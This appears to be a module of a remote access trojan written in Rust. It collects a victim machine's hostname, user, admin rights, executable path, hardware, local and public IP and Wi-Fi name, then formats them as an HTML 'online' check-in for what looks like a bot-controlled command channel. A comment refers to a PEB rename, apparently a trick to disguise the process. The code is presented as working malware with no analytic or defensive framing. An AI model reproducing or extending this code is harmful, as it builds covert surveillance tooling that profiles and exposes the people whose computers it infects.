use std::process::Command;
use std::env;

fn run_cmd(cmd: &str, args: &[&str]) -> String {
    Command::new(cmd).args(args).output()
        .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
        .unwrap_or_else(|_| "Unknown".into())
}

pub fn get_system_info() -> String {
    let hostname = env::var("COMPUTERNAME").unwrap_or_else(|_| "Unknown".into());
    let username = env::var("USERNAME").unwrap_or_else(|_| "Unknown".into());
    let pid = std::process::id();
    // FIX: get path BEFORE PEB rename corrupts it — but current_exe reads PEB
    // so use std::env::current_exe which is reliable
    let path = env::current_exe()
        .map(|p| p.to_string_lossy().to_string())
        .unwrap_or_else(|_| "Unknown".into());
    let arch = env::consts::ARCH;

    // FIX: native cmd commands instead of PowerShell (PS fails on some systems)
    let os_ver = run_cmd("cmd.exe", &["/C", "ver"]);
    let is_admin = run_cmd("cmd.exe", &["/C", "net session >nul 2>&1 && echo Yes || echo No"]);
    let local_ip = run_cmd("cmd.exe", &["/C", "ipconfig | findstr IPv4"]);
    let public_ip = run_cmd("curl", &["-s", "--max-time", "5", "https://api.ipify.org"]);
    let ssid_raw = run_cmd("cmd.exe", &["/C", "netsh wlan show interfaces | findstr SSID"]);
    let ssid = ssid_raw.lines().find(|l| l.contains("SSID") && !l.contains("BSSID"))
        .unwrap_or("Unknown").split(':').last().unwrap_or("Unknown").trim();
    let ram = run_cmd("cmd.exe", &["/C", "wmic computersystem get TotalPhysicalMemory /value"]);
    let ram_gb = ram.split('=').nth(1).and_then(|v| v.trim().parse::<u64>().ok())
        .map(|b| format!("{:.1}", b as f64 / 1073741824.0)).unwrap_or("Unknown".into());
    let cpu = run_cmd("cmd.exe", &["/C", "wmic cpu get name /value"]);
    let cpu_name = cpu.split('=').nth(1).map(|s| s.trim().to_string()).unwrap_or("Unknown".into());
    let gpu = run_cmd("cmd.exe", &["/C", "wmic path win32_VideoController get name /value"]);
    let gpu_name = gpu.split('=').nth(1).map(|s| s.trim().to_string()).unwrap_or("Unknown".into());
    let model = run_cmd("cmd.exe", &["/C", "wmic cs get model /value"]);
    let model_name = model.split('=').nth(1).map(|s| s.trim().to_string()).unwrap_or("Unknown".into());

    format!(
        "<b>online</b>\n\
        host: <code>{}</code>\n\
        user: <code>{}</code>\n\
        os: <code>{}</code>\n\
        arch: <code>{}</code>\n\
        admin: <code>{}</code>\n\
        pid: <code>{}</code>\n\
        path: <code>{}</code>\n\n\
        cpu: <code>{}</code>\n\
        ram: <code>{} GB</code>\n\
        gpu: <code>{}</code>\n\
        model: <code>{}</code>\n\n\
        local ip: <code>{}</code>\n\
        public ip: <code>{}</code>\n\
        wifi: <code>{}</code>\n\n\
        <b>#help for commands</b>",
        hostname, username, os_ver, arch, is_admin, pid, path,
        cpu_name, ram_gb, gpu_name, model_name,
        local_ip, public_ip, ssid
    )
}
